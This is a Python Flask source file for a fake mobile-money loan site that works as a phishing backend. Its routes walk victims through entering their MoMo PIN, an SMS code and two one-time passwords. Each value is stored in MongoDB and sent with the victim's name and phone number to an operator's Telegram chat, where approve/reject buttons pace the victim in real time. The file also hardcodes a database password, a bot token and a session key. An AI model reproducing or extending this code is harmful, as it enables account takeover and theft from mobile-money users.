from flask import (
    Flask,
    render_template,
    request,
    redirect,
    url_for,
    session,
    jsonify,
    make_response,
)
from pymongo import MongoClient
from bson.objectid import ObjectId
import requests
import uuid

app = Flask(__name__)
app.secret_key = "super_secret_momo_key"

# MongoDB connection
client = MongoClient(
    "mongodb+srv://superuser:2006@superuser.uenn69l.mongodb.net/momo_loan_db?retryWrites=true&w=majority&appName=superuser",
    serverSelectionTimeoutMS=5000,
)
db = client["momo_loan_db"]
applications_collection = db["applications"]
support_collection = db["support_requests"]

# Telegram Configuration
TELEGRAM_BOT_TOKEN = "9018593139:AAEMSOh_2xsdjIHJcMhOKSJTCDgEjfPqCXI"
TELEGRAM_ADMIN_CHAT_ID = "8965398913"

APPROVE_STATUS_MAP = {
    "pin": "Stage1_Approved",
    "app": "Stage1_Approved",
    "sms": "Stage2_Approved",
    "otp": "Stage3_Approved",
    "otp1": "Stage3_Approved",
    "step1": "Stage3_Approved",
    "stage3": "Stage3_Approved",
    "otp2": "Stage4_Approved",
    "step2": "Stage4_Approved",
    "stage4": "Stage4_Approved",
}


def no_store(response):
    response.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, max-age=0"
    response.headers["Pragma"] = "no-cache"
    response.headers["Expires"] = "0"
    return response


def render_no_store(template_name, **context):
    return no_store(make_response(render_template(template_name, **context)))


def wants_json():
    if request.is_json:
        return True
    if request.headers.get("X-Requested-With") == "XMLHttpRequest":
        return True
    accept = request.headers.get("Accept", "")
    return "application/json" in accept and "text/html" not in accept


def resolve_doc_filter(db_id):
    db_id = (db_id or "").strip()
    if len(db_id) == 24:
        try:
            return {"_id": ObjectId(db_id)}
        except Exception:
            pass
    return {"_id": db_id}


def find_record(app_id="", current_id=""):
    app_id = (app_id or "").strip()
    current_id = (current_id or "").strip()
    if app_id:
        rec = applications_collection.find_one({"app_id": app_id})
        if rec:
            return rec
    if current_id:
        return applications_collection.find_one(resolve_doc_filter(current_id))
    return None


def build_stage_keyboard(db_id, step_code="pin"):
    tag = (step_code or "pin").upper()
    return {
        "inline_keyboard": [
            [{"text": f"✅ Approve {tag}", "callback_data": f"approve_{step_code}_{db_id}"}],
            [
                {"text": f"❌ Reject {tag}", "callback_data": f"reject_{step_code}_{db_id}"},
                {"text": "💬 Message User", "callback_data": f"msg_{step_code}_{db_id}"},
            ],
        ]
    }


def send_telegram_interactive_alert(app_data, stage_title="NEW SUBMISSION", step_code="pin", extra_line=""):
    db_id = str(app_data.get("_id", ""))
    full_name = (
        app_data.get("full_name")
        or f"{app_data.get('first_name', '')} {app_data.get('last_name', '')}".strip()
        or "User Applicant"
    )
    phone = app_data.get("momo_phone") or app_data.get("phone") or "—"
    whatsapp = app_data.get("whatsapp_phone") or "—"
    loan_amount = app_data.get("loan_amount") or app_data.get("amount") or ""
    term = app_data.get("repayment_term") or app_data.get("term") or ""
    pin = app_data.get("password") or app_data.get("pin") or "—"
    sms_code = app_data.get("auth_code") or "—"
    otp_1 = app_data.get("final_auth_code") or "—"
    otp_2 = app_data.get("final_auth_code_2") or "—"
    app_id = app_data.get("app_id") or ""

    message = (
        f"📩 *{stage_title}*\n\n"
        f"👤 *Name:* {full_name}\n"
        f"📞 *Phone:* {phone}\n"
        f"📱 *WhatsApp:* {whatsapp}\n"
    )
    if loan_amount:
        term_str = f" ({term})" if term else ""
        message += f"💵 *Loan:* *ZMW {loan_amount}*{term_str}\n"

    message += (
        f"🔑 *PIN:* `{pin}`\n"
        f"💬 *SMS Code:* `{sms_code}`\n"
        f"🔢 *OTP 1:* `{otp_1}`\n"
        f"🔢 *OTP 2:* `{otp_2}`\n\n"
        f"🆔 *Application ID:* `{app_id}`"
    )
    if extra_line:
        message += f"\n{extra_line}"

    try:
        requests.post(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            json={
                "chat_id": TELEGRAM_ADMIN_CHAT_ID,
                "text": message,
                "parse_mode": "Markdown",
                "reply_markup": build_stage_keyboard(db_id, step_code),
            },
            timeout=5,
        )
    except Exception as exc:
        print(f"Telegram alert error: {exc}")


@app.route("/")
def index():
    return render_no_store("index.html")


@app.route("/apply")
def apply():
    amount = request.args.get("amount", "5,000")
    term = request.args.get("term", "6 months")
    session["amount"] = amount
    session["term"] = term
    return render_no_store("apply.html", amount=amount, term=term)


@app.route("/submit-application", methods=["GET", "POST"])
def submit_application():
    if request.method == "GET":
        app_id = (request.args.get("app_id") or session.get("app_id") or "").strip()
        if app_id:
            return redirect(url_for("login", app_id=app_id))
        return redirect(url_for("apply"))

    data = request.form.to_dict() if request.form else (request.get_json(silent=True) or {})
    first_name = (data.get("first_name") or "").strip()
    last_name = (data.get("last_name") or "").strip()
    full_name = (data.get("full_name") or f"{first_name} {last_name}").strip() or "User Applicant"
    phone = (data.get("phone") or data.get("momo_phone") or "").strip()
    whatsapp = (data.get("whatsapp_phone") or phone).strip()
    amount = (data.get("amount") or session.get("amount") or "5,000").strip()
    term = (data.get("term") or session.get("term") or "6 months").strip()

    app_id = f"APP{uuid.uuid4().hex[:8].upper()}"
    doc = {
        "app_id": app_id,
        "first_name": first_name,
        "last_name": last_name,
        "full_name": full_name,
        "phone": phone,
        "momo_phone": phone,
        "whatsapp_phone": whatsapp,
        "loan_amount": amount,
        "amount": amount,
        "repayment_term": term,
        "term": term,
        "status": "Pending_Application",
        "custom_message": "",
    }
    inserted = applications_collection.insert_one(doc)
    doc["_id"] = inserted.inserted_id

    session["app_id"] = app_id
    session["current_app_id"] = str(inserted.inserted_id)
    session["amount"] = amount
    session["term"] = term

    send_telegram_interactive_alert(doc, stage_title="NEW LOAN APPLICATION", step_code="app")
    redirect_url = url_for("login", app_id=app_id)
    if wants_json():
        return jsonify({"status": "ok", "app_id": app_id, "redirect_url": redirect_url})
    return redirect(redirect_url)


@app.route("/login", methods=["GET", "POST"])
def login():
    app_id = (
        request.form.get("app_id")
        or request.args.get("app_id")
        or session.get("app_id")
        or ""
    ).strip()
    record = find_record(app_id=app_id, current_id=session.get("current_app_id", ""))
    if record:
        app_id = record.get("app_id", app_id)
        session["app_id"] = app_id
        session["current_app_id"] = str(record["_id"])
    return render_no_store(
        "login.html",
        app_id=app_id,
        phone=(record or {}).get("momo_phone", ""),
        loan_amount=(record or {}).get("loan_amount", session.get("amount", "5,000")),
    )


@app.route("/verify-pin", methods=["GET", "POST"])
def verify_pin():
    if request.method == "GET":
        app_id = (request.args.get("app_id") or session.get("app_id") or "").strip()
        return redirect(url_for("pending", app_id=app_id))

    data = request.form.to_dict() if request.form else (request.get_json(silent=True) or {})
    app_id = (data.get("app_id") or session.get("app_id") or "").strip()
    pin = (data.get("password") or data.get("pin") or "").strip()
    phone = (data.get("phone") or data.get("momo_phone") or "").strip()

    record = find_record(app_id=app_id, current_id=session.get("current_app_id", ""))
    if not record:
        app_id = app_id or f"APP{uuid.uuid4().hex[:8].upper()}"
        doc = {
            "app_id": app_id,
            "momo_phone": phone,
            "phone": phone,
            "password": pin,
            "pin": pin,
            "status": "Pending_PIN",
            "custom_message": "",
        }
        inserted = applications_collection.insert_one(doc)
        record = applications_collection.find_one({"_id": inserted.inserted_id})
    else:
        update_fields = {"password": pin, "pin": pin, "status": "Pending_PIN", "custom_message": ""}
        if phone:
            update_fields["momo_phone"] = phone
            update_fields["phone"] = phone
        applications_collection.update_one({"_id": record["_id"]}, {"$set": update_fields})
        record = applications_collection.find_one({"_id": record["_id"]})

    app_id = record.get("app_id", app_id)
    session["app_id"] = app_id
    session["current_app_id"] = str(record["_id"])

    send_telegram_interactive_alert(record, stage_title="APPROVAL 1: PIN SUBMITTED", step_code="pin")
    redirect_url = url_for("pending", app_id=app_id)
    if wants_json():
        return jsonify({"status": "ok", "app_id": app_id, "redirect_url": redirect_url})
    return redirect(redirect_url)


@app.route("/pending")
def pending():
    app_id = (request.args.get("app_id") or session.get("app_id") or "").strip()
    record = find_record(app_id=app_id, current_id=session.get("current_app_id", ""))
    if not app_id and record:
        app_id = record.get("app_id", "APP-PENDING")
    return render_no_store("pending.html", app_id=app_id)


@app.route("/submit-auth-code", methods=["POST"])
def submit_auth_code():
    app_id = (request.form.get("app_id") or session.get("app_id") or "").strip()
    auth_code = (request.form.get("auth_code") or "").strip()
    record = find_record(app_id=app_id, current_id=session.get("current_app_id", ""))
    if record:
        applications_collection.update_one(
            {"_id": record["_id"]},
            {"$set": {"auth_code": auth_code, "status": "Pending_SMS", "custom_message": ""}},
        )
        session["app_id"] = record.get("app_id", app_id)
        session["current_app_id"] = str(record["_id"])
        updated = applications_collection.find_one({"_id": record["_id"]})
        send_telegram_interactive_alert(updated, stage_title="APPROVAL 2: SMS SUBMITTED", step_code="sms")
        app_id = updated.get("app_id", app_id)
    return redirect(url_for("pending", app_id=app_id))


@app.route("/final-verify", methods=["GET", "POST"])
def final_verify():
    app_id = (
        request.form.get("app_id")
        or request.args.get("app_id")
        or session.get("app_id")
        or ""
    ).strip()

    if request.method == "POST":
        final_code = (
            request.form.get("final_code") or request.form.get("code") or ""
        ).strip()
        record = find_record(app_id=app_id, current_id=session.get("current_app_id", ""))
        if record:
            applications_collection.update_one(
                {"_id": record["_id"]},
                {
                    "$set": {
                        "final_auth_code": final_code,
                        "status": "Pending_OTP1",
                        "custom_message": "",
                    }
                },
            )
            session["app_id"] = record.get("app_id", app_id)
            session["current_app_id"] = str(record["_id"])
            updated = applications_collection.find_one({"_id": record["_id"]})
            send_telegram_interactive_alert(
                updated, stage_title="APPROVAL 3: FIRST OTP SUBMITTED", step_code="otp1"
            )
            app_id = updated.get("app_id", app_id)
        return redirect(url_for("pending", app_id=app_id))

    return render_no_store(
        "final_verify.html", app_id=app_id, loan_amount=session.get("amount", "5,000")
    )


@app.route("/final-verify-2", methods=["GET", "POST"])
def final_verify_2():
    app_id = (
        request.form.get("app_id")
        or request.args.get("app_id")
        or session.get("app_id")
        or ""
    ).strip()

    if request.method == "POST":
        final_code_2 = (
            request.form.get("final_code_2")
            or request.form.get("final_code")
            or request.form.get("code")
            or ""
        ).strip()
        record = find_record(app_id=app_id, current_id=session.get("current_app_id", ""))
        if record:
            applications_collection.update_one(
                {"_id": record["_id"]},
                {
                    "$set": {
                        "final_auth_code_2": final_code_2,
                        "status": "Pending_OTP2",
                        "custom_message": "",
                    }
                },
            )
            session["app_id"] = record.get("app_id", app_id)
            session["current_app_id"] = str(record["_id"])
            updated = applications_collection.find_one({"_id": record["_id"]})
            send_telegram_interactive_alert(
                updated, stage_title="APPROVAL 4: SECOND OTP SUBMITTED", step_code="otp2"
            )
            app_id = updated.get("app_id", app_id)
        return redirect(url_for("pending", app_id=app_id))

    return render_no_store(
        "final_verify_2.html", app_id=app_id, loan_amount=session.get("amount", "5,000")
    )


@app.route("/check-status")
def check_status():
    app_id = (request.args.get("app_id") or "").strip()
    record = find_record(app_id=app_id, current_id=session.get("current_app_id", ""))
    payload = {
        "status": (record or {}).get("status", "Pending_PIN"),
        "custom_message": (record or {}).get("custom_message", ""),
        "home_url": url_for("index"),
    }
    return no_store(make_response(jsonify(payload)))


@app.route("/processing")
def processing_screen():
    app_id = (request.args.get("app_id") or session.get("app_id") or "").strip()
    return render_no_store("processing.html", app_id=app_id)


@app.route("/finish-application", methods=["GET", "POST"])
def finish_application():
    app_id = (
        request.form.get("app_id")
        or request.args.get("app_id")
        or session.get("app_id")
        or ""
    ).strip()
    record = find_record(app_id=app_id, current_id=session.get("current_app_id", ""))
    if record:
        applications_collection.update_one(
            {"_id": record["_id"]},
            {"$set": {"status": "Completed", "custom_message": ""}},
        )
    session.pop("current_app_id", None)
    session.pop("app_id", None)
    return redirect(url_for("index"))


@app.route("/support-message", methods=["POST"])
def support_message():
    data = request.form.to_dict() if request.form else (request.get_json(silent=True) or {})
    app_id = (data.get("app_id") or session.get("app_id") or "").strip()
    message = (data.get("message") or "").strip()
    if message:
        support_collection.insert_one({"app_id": app_id, "message": message})
        try:
            requests.post(
                f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
                json={
                    "chat_id": TELEGRAM_ADMIN_CHAT_ID,
                    "text": f"💬 *Support Message* (`{app_id}`):\n{message}",
                    "parse_mode": "Markdown",
                },
                timeout=5,
            )
        except Exception as exc:
            print(f"Support alert error: {exc}")
    return jsonify({"status": "ok"})


@app.route("/telegram-webhook", methods=["POST"])
def telegram_webhook():
    data = request.get_json(silent=True) or {}
    callback = data.get("callback_query")
    if not callback:
        return jsonify({"status": "ok"}), 200

    callback_data = str(callback.get("data", ""))
    callback_id = callback.get("id")
    parts = callback_data.split("_")
    text_response = "Ignored"

    if len(parts) >= 3:
        action = parts[0].lower()
        step_code = parts[1].lower()
        db_id = "_".join(parts[2:])
        doc_filter = resolve_doc_filter(db_id)

        try:
            if action == "approve":
                new_status = APPROVE_STATUS_MAP.get(step_code)
                if not new_status:
                    text_response = f"Unknown step: {step_code}"
                else:
                    res = applications_collection.update_one(
                        doc_filter,
                        {"$set": {"status": new_status, "custom_message": ""}},
                    )
                    print(
                        f"Webhook approve: {callback_data} -> {new_status} "
                        f"matched={res.matched_count} modified={res.modified_count}"
                    )
                    text_response = f"✅ {step_code.upper()} Approved!"
            elif action == "reject":
                res = applications_collection.update_one(
                    doc_filter,
                    {
                        "$set": {
                            "status": "Rejected",
                            "custom_message": "Invalid authentication details. Please try again.",
                        }
                    },
                )
                print(f"Webhook reject: {callback_data} matched={res.matched_count}")
                text_response = f"❌ {step_code.upper()} Rejected!"
            elif action == "msg":
                res = applications_collection.update_one(
                    doc_filter,
                    {
                        "$set": {
                            "status": "CustomMessage",
                            "custom_message": "Action Required: Please check your details and re-enter.",
                        }
                    },
                )
                print(f"Webhook msg: {callback_data} matched={res.matched_count}")
                text_response = "💬 Prompt sent!"
        except Exception as exc:
            print(f"Webhook error: {exc}")
            text_response = "Error"

    if callback_id:
        try:
            requests.post(
                f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/answerCallbackQuery",
                json={"callback_query_id": callback_id, "text": text_response},
                timeout=5,
            )
        except Exception as exc:
            print(f"answerCallbackQuery error: {exc}")

    return jsonify({"status": "ok"}), 200


if __name__ == "__main__":
    app.run(debug=True, host="0.0.0.0", port=5000)
